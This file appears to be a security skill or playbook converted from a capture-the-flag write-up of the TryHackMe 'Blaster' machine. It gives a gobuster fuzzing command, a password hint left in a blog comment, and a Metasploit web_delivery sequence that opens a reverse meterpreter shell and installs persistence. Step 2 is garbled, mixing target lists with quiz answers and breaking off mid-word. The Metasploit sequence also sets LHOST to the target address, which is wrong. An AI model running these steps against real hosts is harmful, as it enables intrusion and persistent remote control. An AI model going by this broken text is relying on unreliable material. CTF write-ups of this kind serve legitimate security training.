---
id: challenge-blaster-04ee73
name: Blaster
description: ~~{target_ip}/retro/index.php/2019/12/09/ready-player-one/~~ comment -> Leaving myself a note here just in case I forget how to spell it: parzival
category: web
triggers: [blaster, general, unknown]
tools: [gobuster, python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-f77ed03e8b1c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Blaster

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-f77ed03e8b1c.json` (`TECH-DF5FE7809B8C7C83`)
**Source validation:** `imported`

## When to use

- Blaster
- general
- Unknown

## Steps

### 1. gobuster

~~{target_ip}/retro/index.php/2019/12/09/ready-player-one/~~ comment -> Leaving myself a note here just in case I forget how to spell it: parzival

```bash
gobuster dir --url http://{target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 30 -k -x py,html,txt
```

### 2. metasploit

Id Name 0 Python 1 PHP 2 PSH 3 Regsvr32 4 pubprn 5 SyncAppvPublishingServer 6 PSH (Binary) 7 Linux 8 Mac OS X ==copy in cmd compomised before== enter, enter How many ports are open on our target system? *2* Looks like there's a web server running, what is the title of the page we discover when browsing to it? *IIS Windows Server* Interesting, let's see if there's anything else on this web server by fuzzing it. What hidden directory do we discover?*/retro* Navigate to our discovered hidden direct

**Expected:** msfconsole -q ... use exploit/multi/script/web_delivery ... show options ... show targets ... set target PSH ... set LHOST {target_ip} ... set LPORT 1234 ... set payload windows/meterpreter/reverse_http ... run -j ... show sessions ... sessions -i 1 ... run persistence -X

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
